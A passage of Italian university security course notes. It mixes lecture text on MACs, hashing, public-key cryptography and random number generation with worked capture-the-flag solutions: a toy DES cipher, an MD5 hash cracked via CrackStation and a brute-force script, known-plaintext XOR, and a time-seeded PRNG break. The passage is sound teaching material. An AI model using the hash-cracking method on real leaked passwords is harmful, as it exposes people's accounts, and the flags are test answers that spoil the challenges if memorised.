Soluzione \#the description give us a simplified version of DES. \#the first idea is to reconstruct the process \#Rule 1. Choose a plaintext that is divisible into 12bit 'blocks' \#Rule 2. Choose a key at least 8bits in length \#Rule 3. For each block from i=0 while i\<N perform the following operations \#Rule 4. Repeat the following operations on block i, from r=0 while r\<R \#Rule 5. Divide the block into 2 6bit sections Lr,Rr \#Rule 6. Using Rr, "expand" the value from 6bits to 8bits. \# Do this by remapping the values using their index, e.g. \# 1 2 3 4 5 6 -\> 1 2 4 3 4 3 5 6 \#Rule 7. XOR the result of this with 8bits of the Key beginning with Key\[iR+r\] and wrapping back to the \# beginning if necessary. \#Rule 8. Divide the result into 2 4bit sections S1, S2 \#Rule 9. Calculate the 2 3bit values using the two "S boxes" below, using S1 and S2 as input respectively. \# \# S1 0 1 2 3 4 5 6 7 \# 0 101 010 001 110 011 100 111 000 \# 1 001 100 110 010 000 111 101 011 \# \# S2 0 1 2 3 4 5 6 7 \# 0 100 000 110 101 111 001 011 010 \# 1 101 011 000 111 110 010 001 100 \#Rule10. Concatenate the results of the S-boxes into 1 6bit value \#Rule11. XOR the result with Lr \#Rule12. Use Rr as Lr and your altered Rr (result of previous step) as Rr for any further computation on block i \#Rule13 increment r \# Let’s find the other two 3-bit values in a matrix for the S1 and S2 block of rule 9 *def rule9b0(b):* \# get indexed *row = int(b\[0\])* *col = int(b\[1:\], 2)* *matrix = \[\['101','010', '001', '110', '011', '100', '111', '000'\],* *\['001','100','110','010','000','111','101','011'\]\]* *return matrix\[row\]\[col\]* *def rule9b1(b):* \# get indexed *row = int(b\[0\])* *col = int(b\[1:\], 2)* *matrix = \[\['100','000','110','101','111','001','011','010'\],* *\['101','011','000','111','110','010','001','100'\]\]* *return matrix\[row\]\[col\]* \# We need to convert the text into bits (8 binary bits, hence the “08b” in the code) *def string2binary(text):*

```
    return ' '.join(f"{ord(c):08b}" for c in text)
```

\# Similarly, we convert the binary to the string (similar reasoning with the same code, but in reverse) *def binary2string(text):*

```
    return ' '.join(f"{ord(c):08b}" for c in text)
```

\# Made for rule 5 (Divide the block into 2 6bit sections Lr,Rr) \# To do that, we just iterate in row the blocks, iterating up until 6 for the first one \# and, for the second one, starting from the 6th block all the way to the end *def splitblock(block):*

*Lr = block\[:6\]*

*Rr = block\[6:\]* *return Lr, Rr* \# Made for rule 6 \# Using Rr, "expand" the value from 6bits to 8bits. Do this by remapping the values using their index, e.g. \# 1 2 3 4 5 6 -\> 1 2 4 3 4 3 5 6. In the code we use this exact reasoning *def expand\_miniblock(b):* *return b\[0\] + b\[1\] + b\[3\] + b\[2\] + b\[3\] + b\[2\] + b\[4\] + b\[5\]* \# XOR function already defined for rule 7 XOR the result of this with 8bits of the Key beginning with \# Key\[iR+r\] and wrapping back to the beginning if necessary. \# To accomplish the function, we take “a” and “b” in binary and return the result XORed in string form *def xor(a, b):* *res = int(a, 2) ^ int(b, 2)* *return f"{res:08b}"* \# The whole function of encryption (the decryption follows up right ahead this one); R stays for “rounds”, \# so it does around a binary *def encrypt(text, key, R):* *text\_encr = ' '* \#Rule 1 Choose a plaintext that is divisible into 12bit 'blocks' (so we use the modulo, as done with \# even numbers usually) *text\_bin = string2binary(text)* *if (len(text\_bin) % 12 != 0):* *raise Exception(f'Rule 1 not respected.')* \#Rule 2 Choose a key at least 8 bits in length (so just checking the length with “len”) *key\_bin = string2binary(key)* *if (len(text\_bin) \< 8):* *raise Exception('Rule 2 not respected')* \# Rule 3 For each block from i=0 while i\<N perform the following operations \# What we are doing here with the double slash (//) is the “floor” division, so \# divides the first number by the second number and rounds the result down to the nearest integer \# (or whole number). We make this to have 12-bit divisible blocks

```
    for bnum in range(len(text_bin) // 12):
```

*i = bnum* \# define the block, with a start index for a 12-bit block and the end is similar but adding one to the sum *from\_ = 0 + 12\*bnum* *to\_ = 12 \* (bnum + 1)* *block = text\_bin\[from\_:to\_\]* \# So the block will iterate all the way in the text \# Rule 4 Repeat the following operations on block i, from r=0 while r\<R *for r in range(R):* \# Rule 5 Divide the block into 2 6bit sections Lr,Rr

*Lr, Rr = splitblock(block)* \# Rule 6 Using Rr, "expand" the value from 6bits to 8bits. Do this by remapping the values using \# their index - e.g., 1 2 3 4 5 6 -\> 1 2 4 3 4 3 5 6

*Rr\_expanded = expand\_miniblock(Rr)* \# Rule 7 XOR the result of this with 8bits of the Key beginning with Key\[iR+r\] and wrapping back \# the beginning if necessary. *curr\_key = key\_bin\[(i\* R + r) : ((i\* R + r)+8)\]*

*Rr\_exp\_xor\_key = xor(Rr\_expanded, curr\_key)* \# Rule 8 Divide the result into two 4-bit sections S1, S2

*Rr\_exp\_xor\_key\_0 = Rr\_exp\_xor\_key\[:4\]*

*Rr\_exp\_xor\_key\_1 = Rr\_exp\_xor\_key\[4:\]* \# Rule9 Calculate the two 3-bit values using the two "S boxes" below, using S1 and S2 as input \#respectively.

*Rr\_exp\_xor\_key\_0\_conv = rule9b0(Rr\_exp\_xor\_key\_0)*

*Rr\_exp\_xor\_key\_1\_conv = rule9b1(Rr\_exp\_xor\_key\_1)* \#Rule10 Concatenate the results of the S-boxes into one 6bit value

*Rr\_sboxes = Rr\_exp\_xor\_key\_0\_conv + Rr\_exp\_xor\_key\_1\_conv* *if len(Rr\_sboxes) != 6:* *raise Exception("Error on Rule 10")* \#Rule11 XOR the result with Lr

*Rr\_alt = xor(Lr, Rr\_sboxes)\[2:\]* \#Rule12 Use Rr as Lr and your altered Rr (result of previous step) as Rr for any further \#computation on block i *block = Rr + Rr\_alt* \#end of step - Rule13 Increment R (already incremented because of the *for* lop nature) \#append the result. *text\_encr += block* *return text\_encr* \# solution *def decrypt(text, key, R):* *text\_dec = ' '* \#the text is already in the bit format. \#we only need to convert the key *text\_bin = text* *key\_bin = string2binary(key)* *if (len(text\_bin) \< 8):* *raise Exception('Rule 2 not respected')* \#like the previous cycle, we need to iterate over the blocks. \#since the blocks are independent between each other, we can use the \#same order of the encryption algorithm

```
    for bnum in range(len(text_bin) // 12):
```

*i = bnum* \#define the block *from\_ = 0 + 12\*bnum* *to\_ = 12 \* (bnum + 1)* *block = text\_bin\[from\_:to\_\]* \#we now need to reverse the rule4 loop \#since this time the results obtained in a specific round affect the \#next one, we use the reverse order \#our goal is to retrieve the original Lr and Rr *for r in range(R-1, -1, -1):*

\#in the first round we obtain the components \# block = Lr + Rr

*Rr, Rr\_alt = splitblock(block)* \#to reverse Rule11 we can use the xor properties \#e.g.: A xor B = C, C xor B = A \#however, we need to have one of the components at least (A or B) since \# we have C \# N.B. we have something useful. Which is Rr. \# We know half of the info! we can easily obtain Rr\_sboxes \# compute from rule6 to rule10, where Lr is not involved at all \# Rule 6 \# Using Rr, "expand" the value from 6bits to 8bits. Do this by remapping the values using their \# index, e.g., 1 2 3 4 5 6 -\> 1 2 4 3 4 3 5 6

*Rr\_expanded = expand\_miniblock(Rr)* \#Rule 7 XOR the result of this with 8bits of the Key beginning with Key\[iR+r\] and wrapping back \# the beginning if necessary. *curr\_key = key\_bin\[(i\* R + r) : ((i\* R + r)+8)\]*

*Rr\_exp\_xor\_key = xor(Rr\_expanded, curr\_key)* \#Rule 8 Divide the result into 2 4bit sections S1, S2

*Rr\_exp\_xor\_key\_0 = Rr\_exp\_xor\_key\[:4\]*

*Rr\_exp\_xor\_key\_1 = Rr\_exp\_xor\_key\[4:\]* \#Rule9 Calculate the 2 3bit values using the two "S boxes" below, using S1 and S2 as input \#respectively.

*Rr\_exp\_xor\_key\_0\_conv = rule9b0(Rr\_exp\_xor\_key\_0)*

*Rr\_exp\_xor\_key\_1\_conv = rule9b1(Rr\_exp\_xor\_key\_1)*

*Rr\_sboxes = Rr\_exp\_xor\_key\_0\_conv + Rr\_exp\_xor\_key\_1\_conv* \#Rule10 Concatenate the results of the S-boxes into 1 6bit value *if len(Rr\_sboxes) != 6:* *raise Exception("Error on Rule 10")* \#we can finally obtain Lr

*Lr = xor(Rr\_alt, Rr\_sboxes)*

*Lr = Lr\[2:\]* *block = Lr + Rr* \#obtain the new block *new\_block = Lr + Rr* \#print(new\_block) \# raise Exception('\# DEBUG: ') \#append the result. *text\_dec += new\_block* \#Convert from 8digit bits into the integer, and then \#in the ascii representation *res = ' '*

```
    for i in range(len(text_dec) // 8):
```

*res += chr(int(text\_dec\[(i \* 8): ((i+1) \* 8)\] ,2))* *print(res)* \#print(encrypt('abc', 'Mu', 2)) *puzzle = "011001010010001010001100010110000001000110000101"* *key\_ex = 'Mu'*

*R\_ex = 2* \#decrypt(puzzle, key\_ex, R\_ex) \#flag: Min0n! decrypt(encrypt('Min0n!', 'Mu', 2), 'Mu', 2) \#driver code example

## Lezione 5: Strumenti crittografici/Cryptographic tools Pt. 2 (Conti)

Un altro tipo di minaccia che esiste per i dati è la mancanza di autenticazione dei messaggi/message authentication. In questo caso, l'utente non è sicuro dell'autore del messaggio. L'autenticazione del messaggio può essere fornita mediante tecniche crittografiche che utilizzano chiavi segrete come nel caso della crittografia.

Requisiti di un meccanismo autenticazione:

- Rivelazione: Significa rilasciare il contenuto del messaggio a qualcuno che non possiede una chiave crittografica appropriata.
- Analisi del traffico: Determinazione del modello di traffico attraverso la durata della connessione e la frequenza delle connessioni tra le diverse parti.
- Inganno: Aggiunta di messaggi fuori contesto da una fonte fraudolenta in una rete di comunicazione. Questo porta alla sfiducia tra le parti che comunicano e può anche causare la perdita di dati critici.
- Modifica del contenuto: Modifica del contenuto di un messaggio. Ciò include l'inserimento di nuove informazioni o la cancellazione/modifica di quelle esistenti.
- Modifica della sequenza: Modifica dell'ordine dei messaggi tra le parti. Ciò include l'inserimento, la cancellazione e il riordino dei messaggi.
- Modifica dei tempi: Include il replay e il ritardo dei messaggi inviati tra le diverse parti. In questo modo viene interrotto anche il tracciamento della sessione.
- Rifiuto della fonte: Quando la fonte nega di essere l'originatore di un messaggio.
- Rifiuto della destinazione: Quando il destinatario del messaggio nega la ricezione.

In generale:

- Protegge dagli attacchi attivi
- Verifica l'autenticità del messaggio ricevuto
- Contenuto inalterato
- Da una fonte autentica
- Tempestivo e nella sequenza corretta
- Può utilizzare la crittografia convenzionale
- Solo il mittente e il destinatario hanno la chiave necessaria
- Oppure un meccanismo di autenticazione separato
- Aggiunta del tag di autenticazione al messaggio in chiaro

L'algoritmo MAC è una tecnica crittografica a chiave simmetrica per fornire l'autenticazione dei messaggi. Per stabilire il processo di MAC, il mittente e il destinatario condividono una chiave simmetrica K. In sostanza, il MAC è una somma di controllo crittografata generata sul messaggio sottostante e inviata insieme a un messaggio per garantirne l'autenticazione.

Il processo di utilizzo del MAC per l'autenticazione è illustrato nell’immagine seguente.

![Image on page 39, not described yet](images/329413bf2eb3.webp)

Cerchiamo ora di comprendere l'intero processo in dettaglio:

- Il mittente utilizza un algoritmo MAC pubblicamente noto, inserisce il messaggio e la chiave segreta K e produce un valore MAC.
- Come l'hash, anche la funzione MAC comprime un input arbitrariamente lungo in un output di lunghezza fissa. La differenza principale tra hash e MAC è che il MAC utilizza la chiave segreta durante la compressione.
- Il mittente inoltra il messaggio insieme al MAC. In questa sede si assume che il messaggio sia inviato in chiaro, poiché si tratta di fornire l'autenticazione dell'origine del messaggio e non la riservatezza. Se è richiesta la riservatezza, il messaggio deve essere crittografato.
- Quando riceve il messaggio e il MAC, il ricevitore inserisce il messaggio ricevuto e la chiave segreta condivisa K nell'algoritmo MAC e computa nuovamente il valore MAC.
- Il ricevitore verifica ora l'uguaglianza tra il MAC appena calcolato e quello ricevuto dal mittente. Se coincidono, il destinatario accetta il messaggio e si assicura che sia stato inviato dal mittente previsto.
- Se il MAC calcolato non corrisponde a quello inviato dal mittente, il destinatario non può stabilire se è il messaggio a essere stato alterato o se è l'origine a essere stata falsificata. In definitiva, il destinatario assume con sicurezza che il messaggio non sia autentico.

*Limitazioni del MAC*

Esistono due limitazioni principali del MAC, entrambe dovute alla natura simmetrica del suo funzionamento.

1) Stabilire un segreto condiviso.

- Può fornire l'autenticazione dei messaggi tra utenti legittimi prestabiliti che dispongono di una chiave condivisa.
- Ciò richiede la creazione di un segreto condiviso prima dell'uso del MAC.

2) Impossibilità di fornire il non ripudio

- La non ripudiabilità è la garanzia che l'originatore di un messaggio non possa negare messaggi e impegni o azioni precedentemente inviati.
- La tecnica MAC non fornisce un servizio di non ripudio. Se il mittente e il destinatario sono coinvolti in una disputa sull'origine del messaggio, i MAC non possono fornire una prova che il messaggio sia stato effettivamente inviato dal mittente.
- Anche se nessuna terza parte può calcolare il MAC, il mittente potrebbe negare di aver inviato il messaggio e sostenere che il destinatario lo ha falsificato, poiché è impossibile determinare quale delle due parti ha calcolato il MAC.

Similmente, gli algoritmi di hash sicuro, noti anche come SHA (Secure Hash Algorithms), sono una famiglia di funzioni

![Image on page 40, not described yet](images/003592608f58.webp)

crittografiche progettate per garantire la sicurezza dei dati.

Funzionano trasformando i dati con una funzione hash: un algoritmo che consiste in operazioni bitwise (bit per bit), addizioni in modulo e funzioni di compressione.

La funzione hash produce quindi una stringa di dimensioni fisse che non assomiglia affatto all'originale. Questi algoritmi sono progettati per essere funzioni unidirezionali, il che significa che una volta trasformati nei rispettivi valori hash, è praticamente impossibile ritrasformarli nei dati originali. Alcuni algoritmi di interesse sono SHA-1, SHA-2 e SHA-3, ognuno dei quali è stato successivamente progettato con una crittografia sempre più forte in risposta agli attacchi degli hacker. SHA-0, ad esempio, è ormai obsoleto a causa delle vulnerabilità ampiamente esposte.

Un'applicazione comune di SHA è la crittografia delle password, in quanto il lato server deve tenere traccia solo del valore hash di un utente specifico, piuttosto che della password vera e propria. Ciò è utile nel caso 40 in cui un utente malintenzionato si introduca nel database, in quanto troverà solo le funzioni hash e non le password effettive, per cui se dovesse inserire il valore hash come password, la funzione hash lo convertirebbe in un'altra stringa e quindi negherà l'accesso.

Inoltre, gli SHA presentano l'effetto valanga, per cui la modifica di pochissime lettere crittografate provoca un grande cambiamento nell'output; o al contrario, stringhe drasticamente diverse producono valori hash simili. Questo effetto fa sì che i valori hash non forniscano alcuna informazione sulla stringa in ingresso, come ad esempio la sua lunghezza originale. Inoltre, gli SHA sono utilizzati anche per rilevare la manomissione dei dati da parte degli aggressori: se un file di testo viene leggermente modificato e in modo appena percettibile, il valore hash del file modificato sarà diverso dal valore hash del file originale e la manomissione sarà piuttosto evidente.

Le proprietà di una funzione hash sono le seguenti:

- HH produce un risultato di lunghezza fissa.
- Applicato a dati di qualsiasi dimensione
- HH(xx) è relativamente facile da calcolare per qualsiasi dato xx.
- È computazionalmente inefficace trovare xx tale che HH(xx) = ℎ
- Proprietà unidirezionale
- (dato xx) è computazionalmente impossibile trovare y ≠ x tale che HH(yy) = HH(xx)
- Debole resistenza alle collisioni
- Computazionalmente impossibile trovare qualsiasi coppia (xx, yy) tale che HH(xx) = HH(yy)
- Forte resistenza alle collisioni
- Due approcci di attacco
- Crittoanalisi
- Sfruttare la debolezza logica negli algoritmi
- Attacco a forza bruta
- Prova molti input
- Forza proporzionale alla dimensione del codice hash
- Algoritmo hash SHA più utilizzato
- SHA-1 fornisce hash a 160 bit
- Più recenti SHA-256, SHA-384, SHA-512 offrono dimensioni e sicurezza migliorate

L'asimmetrico è una forma di crittosistema in cui la crittografia e la decrittografia vengono eseguite utilizzando chiavi diverse: la chiave pubblica (nota a tutti) e la chiave privata (chiave segreta). Questa è nota come crittografia a chiave pubblica.

*Caratteristiche della chiave di crittografia pubblica:*

- La crittografia a chiave pubblica è importante perché non è possibile determinare la chiave di decrittografia conoscendo solo l'algoritmo crittografico e la chiave di crittografia.
- Una delle due chiavi (pubblica e privata) può essere utilizzata per la crittografia e l'altra per la decrittografia.
- Grazie al sistema di crittografia a chiave pubblica, le chiavi pubbliche possono essere liberamente condivise, consentendo agli utenti un metodo facile e conveniente per crittografare i contenuti e verificare le firme digitali, mentre le chiavi private possono essere tenute segrete, garantendo che solo i proprietari delle chiavi private possano decifrare i contenuti e creare firme digitali.
- Il crittosistema a chiave pubblica più utilizzato è RSA (Rivest-Shamir-Adleman). La difficoltà di trovare i fattori primi di un numero composto è la spina dorsale di RSA.

*Esempio*:

Le chiavi pubbliche di ogni utente sono

![Image on page 42, not described yet](images/45c3b6db86c1.webp)

presenti nel Registro delle chiavi pubbliche. Se

B vuole inviare un messaggio riservato a C, allora B cripta il messaggio utilizzando la chiave pubblica di C. Quando C riceve il messaggio da B, C può decriptarlo utilizzando la propria chiave privata. Quando C riceve il messaggio da B, può decifrarlo utilizzando la propria chiave privata. Nessun altro destinatario oltre a C può decifrare il messaggio perché solo C conosce la sua chiave privata.

*Componenti della crittografia a chiave pubblica:*

- Testo in chiaro / plaintext:
- È il messaggio leggibile o comprensibile. Questo messaggio viene dato in ingresso all'algoritmo di crittografia.
- Testo cifrato / ciphertext:
- Il testo cifrato viene prodotto come output dell'algoritmo di crittografia. Questo messaggio non è semplicemente comprensibile.
- Algoritmo di crittografia:
- L'algoritmo di crittografia viene utilizzato per convertire il testo in chiaro in testo cifrato.
- Algoritmo di decifrazione:
- Accetta in ingresso il testo cifrato e la chiave corrispondente (chiave privata o chiave pubblica) e produce il testo in chiaro originale.
- Chiave pubblica e privata:
- Una chiave privata (chiave segreta) o pubblica (nota a tutti) viene utilizzata per la crittografia e l'altra per la decrittografia.

*Caratteristiche:*

![Image on page 42, not described yet](images/55bfce5a803c.webp)

1. Creazione di coppie di chiavi semplice dal punto di vista computazionale

2. Il mittente, che conosce la chiave pubblica, può crittografare i messaggi con facilità computazionale per crittografare i messaggi

3. Il destinatario, che conosce la chiave privata, può decifrare il testo per decifrare il testo cifrato

4. Computazionalmente non fattibile per l'avversario determinare la chiave privata dalla chiave pubblica

5. Computazionalmente non fattibile per l'avversario recuperare il messaggio originale

6. Utile se una delle due chiavi può essere usata per ogni ruolo

*Punti deboli della crittografia a chiave pubblica:*

- La crittografia a chiave pubblica è vulnerabile agli attacchi Brute-force.
- Questo algoritmo fallisce anche quando l'utente perde la sua chiave privata, allora la Crittografia a chiave pubblica diventa l'algoritmo più vulnerabile.
- La crittografia a chiave pubblica è anche debole nei confronti degli attacchi man in the middle. In questo attacco una terza parte può interrompere la comunicazione a chiave pubblica e quindi 42 modificare le chiavi pubbliche.
- Se la chiave privata dell'utente utilizzata per la creazione del certificato a un livello superiore nella gerarchia dei server PKI (Public Key Infrastructure) viene compromessa o divulgata accidentalmente, è possibile anche un "attacco man-in-the-middle", che rende completamente insicuro qualsiasi certificato subordinato. Questo è anche il punto debole della crittografia a chiave pubblica.

*Applicazioni della crittografia a chiave pubblica:*

- Crittografia/decrittografia:

La riservatezza può essere ottenuta utilizzando la crittografia a chiave pubblica. In questo caso il testo in chiaro viene crittografato utilizzando la chiave pubblica del destinatario. In questo modo si garantisce che nessuno, al di fuori della chiave privata del destinatario, possa decifrare il testo cifrato.

- Firma digitale:

La firma digitale serve per l'autenticazione del mittente. In questo caso il mittente cripta il testo in chiaro utilizzando la propria chiave privata. Questo passaggio assicura l'autenticazione del mittente perché il destinatario può decifrare il testo cifrato solo con la chiave pubblica del mittente.

- Scambio di chiavi:

Questo algoritmo può essere utilizzato sia per la gestione delle chiavi che per la trasmissione sicura dei dati.

I numeri casuali sono utili per una serie di scopi, come la generazione di chiavi di crittografia dei dati, la simulazione e la modellazione di fenomeni complessi e la selezione di campioni casuali da insiemi di dati più ampi. Sono stati utilizzati anche dal punto di vista estetico, ad esempio nella letteratura e nella musica, e sono ovviamente sempre più popolari nei giochi e nelle scommesse. Quando si parla di numeri singoli, un numero casuale è un numero estratto da un insieme di valori possibili, ognuno dei quali è ugualmente probabile, cioè una distribuzione uniforme. Quando si parla di una sequenza di numeri casuali, ogni numero estratto deve essere statisticamente indipendente dagli altri.

Con l'avvento dei computer, i programmatori hanno riconosciuto la necessità di introdurre la casualità in un programma informatico. Tuttavia, per quanto possa sembrare sorprendente, è difficile che un computer faccia qualcosa per caso. Un computer segue le sue istruzioni alla cieca ed è quindi completamente prevedibile. Esistono due approcci principali per generare numeri casuali utilizzando un computer: I generatori di numeri pseudo-casuali (PRNG) e i generatori di numeri casuali veri (TRNG). Questi approcci hanno caratteristiche molto diverse e ognuno ha i suoi pro e i suoi contro.

In sostanza, i PRNG sono algoritmi che utilizzano formule matematiche o semplicemente tabelle precalcolate per produrre sequenze di numeri che appaiono casuali.

La differenza di base tra i PRNG e i TRNG è facile da capire se si confrontano i numeri casuali generati dal computer con i lanci di un dado. Poiché i PRNG generano numeri casuali utilizzando formule matematiche o elenchi precalcolati, l'uso di un PRNG corrisponde al lancio di un dado molte volte e alla scrittura dei risultati. Ogni volta che si chiede il lancio di un dado, si ottiene il successivo dell'elenco. In effetti, i numeri sembrano casuali, ma in realtà sono predeterminati. I TRNG funzionano facendo in modo che un computer lanci effettivamente il dado o, più comunemente, utilizzano qualche altro fenomeno fisico che è più facile da collegare a un computer rispetto a un dado.

I PRNG sono efficienti, cioè possono produrre molti numeri in poco tempo, e deterministici, cioè una data sequenza di numeri può essere riprodotta in un secondo momento se si conosce il punto di partenza della sequenza. L'efficienza è una caratteristica positiva se l'applicazione ha bisogno di molti numeri, mentre il determinismo è utile se è necessario riprodurre la stessa sequenza di numeri in un secondo momento. I PRNG sono tipicamente periodici, il che significa che la sequenza si ripeterà. Anche se la periodicità non è quasi mai una caratteristica desiderabile, i PRNG moderni hanno un periodo così lungo che può essere ignorato per la maggior parte degli scopi pratici.

Queste caratteristiche rendono i PRNG adatti ad applicazioni in cui sono richiesti molti numeri e in cui è utile che la stessa sequenza possa essere riprodotta facilmente. Esempi popolari di tali applicazioni sono le applicazioni di simulazione e modellazione. I PRNG non sono adatti ad applicazioni in cui è importante che i numeri siano davvero imprevedibili, come la crittografia dei dati e il gioco d'azzardo.

Rispetto ai PRNG, i TRNG estraggono la casualità da fenomeni fisici e la introducono in un computer. Si può immaginare che si tratti di un dado collegato a un computer, ma in genere si utilizza un fenomeno fisico che è più facile da collegare a un computer rispetto a un dado. Il fenomeno fisico può essere molto semplice, come le piccole variazioni nei movimenti del mouse o nel tempo che intercorre tra la pressione dei tasti. In pratica, però, bisogna fare attenzione alla fonte che si sceglie. Ad esempio, può essere complicato utilizzare le sequenze di tasti in questo modo, perché spesso le sequenze di tasti vengono bufferizzate dal sistema operativo del computer, il che significa che vengono raccolte diverse sequenze di tasti prima di essere inviate al programma che le attende. Per il programma in attesa dei tasti, sembrerà che i tasti siano stati premuti quasi simultaneamente e forse non c'è molta casualità.

## Esercizi Lezione 5

1) Crack the Hash: Testo, aiuti e soluzione

Testo

*It’s happened again! Some of our beloved friends at linkedin.com forgot to salt their password hashes. Due* *to a rather interesting SQL injection issue, a hacker group has published the following MD5 hash online! Can* *you crack it?*

*Hash: \`365d38c60c4e98ca5ca6dbc02d396e53\`*

*Hint. Use a md5 cracker*

Aiuto:

1) The description suggests that the MD5 has been already cracked and that you can find the solution online. Write on your research engine (e.g., Google) “MD5 cracker”. You can find several web pages where you insert an MD5, and they give you a solution.

Soluzione

Molto semplice, letteralmente abbiamo una hash MD5 e quindi la traduciamo.

*We have the following MD5 hash:* *365d38c60c4e98ca5ca6dbc02d396e53*

*The description suggests us to use a tool.* *https://crackstation.net/* *the password is password12345*

Normalmente, l'algoritmo crittografico MD5 non è sempre reversibile.

È possibile criptare una parola in MD5, ma non è possibile creare la funzione inversa per decriptare un hash MD5 nel testo in chiaro (perlomeno, non di tutte). Questa è la proprietà di una funzione di hash. Pertanto, purtroppo, non è neanche possibile passare per un’implementazione Python universale (è anche possibile realizzare un algoritmo, ma potrebbe non funzionare mai, in quanto tocca ricercare tutte le possibili combinazioni e, casualmente per forza bruta, si potrebbe arrivarvi; tuttavia, può avere un tempo di esecuzione lungo *quanto la vita dell’universo*).

Una possibile implementazione totalmente bruteforce prova tutte le possibili combinazioni e funziona in alcuni casi limitati, come riporto di seguito: *import hashlib* \#library used for MD5/SHA, etc. *def md5reversehashing(text):* *for i in range(0, 100000000):* \# 100000000 is the number of possible combinations *hash\_object = hashlib.md5(str(i).encode())* \# convert the number to a string and encode it *if hash\_object.hexdigest() == text:* \# if the hash is equal to the text *print(i)* \# print the number *break* \#Driver Code *md5reversehashing('e10adc3949ba59abbe56e057f20f883e')* \# 123456 \#md5reversehashing('365d38c60c4e98ca5ca6dbc02d396e53') \# This one coming from the challenges is not working

2) Ready XOR Not: Testo, aiuti e soluzione

Testo *original data: "El Psy Congroo"* *encrypted data: "IFhiPhZNYi0KWiUcCls="* *encrypted flag: "I3gDKVh1Lh4EVyMDBFo="*

*The flag is a composition of two names (two animals (?)).*

Aiuti:

1) You can notice the following:

- The encrypted strings are in base64. Decode them!
- All the strings have the same length
- The challenge is named “xor” … this should suggest you something

2) To obtain the flag, you need to decrypt it.

Since we have an example of plaintext and its encrypted counterparts, you can use the “xor” property to find the key: remember, you need to first represent the characters as “ascii numbers”, xor them, and reconvert it into ascii char.

Soluzione *import base64* *original\_data = "El Psy Congroo"* *encrypted\_data = "IFhiPhZNYi0KWiUcCls="* *encrypted\_flag = "I3gDKVh1Lh4EVyMDBFo="* \# we can note that all the strings have the same length \# since we have an example of encryption, and we know that this is a xor, \# we can simply try to obtain the key in the example, and apply it to the \# crypted flag \# Usual function to decode base64 strings *def base64tostring(text):*

```
    return base64.b64decode(text).decode('utf-8', errors="ignore")
```

\#decode the encryption from base64 *enc\_data= base64tostring(encrypted\_data)* *enc\_flag= base64tostring(encrypted\_flag)* \#we know apply the xor to obtain the key \# So, we take the position of each character of “x” and “y” and then, iterating, \# using the zip() function, which returns a zip object (an iterator of tuples where the first item in each \#passed iterator is paired together), and then the second item in each passed iterator are paired \# together etc. Given the ordinary XOR logic, we take the key via the XOR between raw and encoded data *key = ' '.join(\[chr(ord(x) ^ ord(y)) for x, y in zip(original\_data, enc\_data)\])* *print('key:\\t',key)* \#this seems a reasonable key *flag = ' '.join(\[chr(ord(x) ^ ord(y)) for x, y in zip(enc\_flag, key)\])* *print("Flag:\\t", flag)* \#flag: FLAG=Alpacaman

3) Top: Testo, Aiuti e soluzione

Testo

*Perfectly secure. That is for sure! Or can break it and reveal my secret?*

*We are given an encryption script and a file which is encrypted with it*

Ci vengono appunto dati due file: un file Python “top.py”, che riportiamo sotto e un file criptato con quello, nello specifico “top\_secret” senza estensione. Qui di seguito, appunto, *top.py*. *import random* *import sys* *import time* \# Let’s import the main modules, especially “time” to take the current system time, “random” \# to use the time for the seed of the randomness choice and then “sys”, in order to \# open in writeback mode and writing the bytes with algorithm here *cur\_time = str(time.time()).encode('ASCII')* \# So, the idea is taking the current time and encode the string in ASCII *random.seed(cur\_time)* \# then “plant” the seed for the randomness *msg = input('Your message: ').encode('ASCII')* \# The input, also, is in ASCII *key = \[random.randrange(256) for \_ in msg\]* \# We put the random range up until all the 256 characters of ASCII Encoding, looping \# in all of the message \# What we are doing here is creating a zip function, so we apply the XOR function \# and then XORing the entire message + the current time with the XOR sign (0x88) of the current \# time (in length) + the key itself; we can see we repeat the same data X number of times; that’s the \# vulnerability *c = \[m ^ k for (m,k) in zip(msg + cur\_time, key + \[0x88\]\*len(cur\_time))\]* \# In the end, we just write the file entirely in the buffer *with open(sys.argv\[0\], "wb") as f:* *f.write(bytes(c))*

Il file “top\_secret” è composto dal seguente testo: f¸�,¹ÚfœX‚^ß÷” qDµ8{»tI±y†•Vu³Þ\[�H° Å†ýã" ¿ô’oVŽ¥©—¹½¹»¿¹±¹»»¦°¿º°¿½º

Aiuti:

1) We are given a script that generated the encrypted file. The challenge here is to spot potential vulnerabilities. The first thing to do is to debug it; we can find the following steps:

- Set a seed with a time.
- Get an input string
- Define a key for the string
- Encryption: the final output is the concatenation of both encrypted message and encrypted time!

2) The time characters are encrypted with some fixed values (0x88). Since we are talking about a xor operation, we can retrieve the original time. To know the length, get a time variable and see how many characters we do have.

Then, once we have the “plain” time, we ca regenerate the original sequence of characters that compose the key … and apply it to the encrypted text. We finally have the flag.

Soluzione \#the encryption is composed by a xor between a character and a key. \#the message is the concatenation of msg + cur\_time \#the key is the concatenation of the list of keys + list of 0x88 \#\#\#\#--------RESOLUTION ----------------- \#we know that \|msg\| = \|key\|, and \|cur\_time\| = \|\[0x88\]\| \#we can use the xor property to retrieve the cur\_time of the execution \#useful to use "rb" to read in binary and open correctly the file \#otherwise, it won't work (infact, as a no extension file, is considered binary) *with open("top\_secret", "rb") as f:* *secret = f.read()* \#let's try to think about the algorithm \#there's a message which is encoded in ascii, \#a key selected randomly using the current time as the seed \#and a xor function between the message and the key \#and 0x88, multiplied X times with the length of the current time \#we can see that the time length is added many times \#so we can xor it subtracting from the ‘secret’ string the ‘cur\_time’ length, given how many times is \#repeated, also knowing the XOR function has a vulnerability because of it *sec\_time = secret\[-len(cur\_time):\]* *plain\_time = ' '.join(\[chr(m ^ k) for (m, k) in zip(sec\_time, \[0x88\]\*len(cur\_time))\])* *print(f"Plain time:\\t{plain\_time}")* \#what we printed seems a correct datatime format \# we now leverage on the pseudonumber vulnerabilities \# the algorithm set a seed, so it is not random the generator. \# So, we plant the seed as the plain\_time encoded in ASCII in order to correctly read it *random.seed(plain\_time.encode("ASCII"))* \# get the keys, so we iterate on each key into the secret string subtracting the current time \# and then reapplying the given XOR function to the new plain text, printing it *keys\_secret = \[random.randrange(256) for \_ in secret\[:-len(cur\_time)\]\]* *plain\_text = ' '.join(\[chr(m ^ k) for (m, k) in zip(secret\[:-len(cur\_time)\], keys\_secret)\])* *print(plain\_text)* \#flag reached \# Here is your flag: 34C3\_otp\_top\_pto\_pot\_tpo\_opt\_wh0\_car3s

Stampa:

*Plain time: 1513719133.8728752*

*Here is your flag: 34C3\_otp\_top\_pto\_pot\_tpo\_opt\_wh0\_car3s*

4) Repeated XOR: Testo e soluzione

Testo

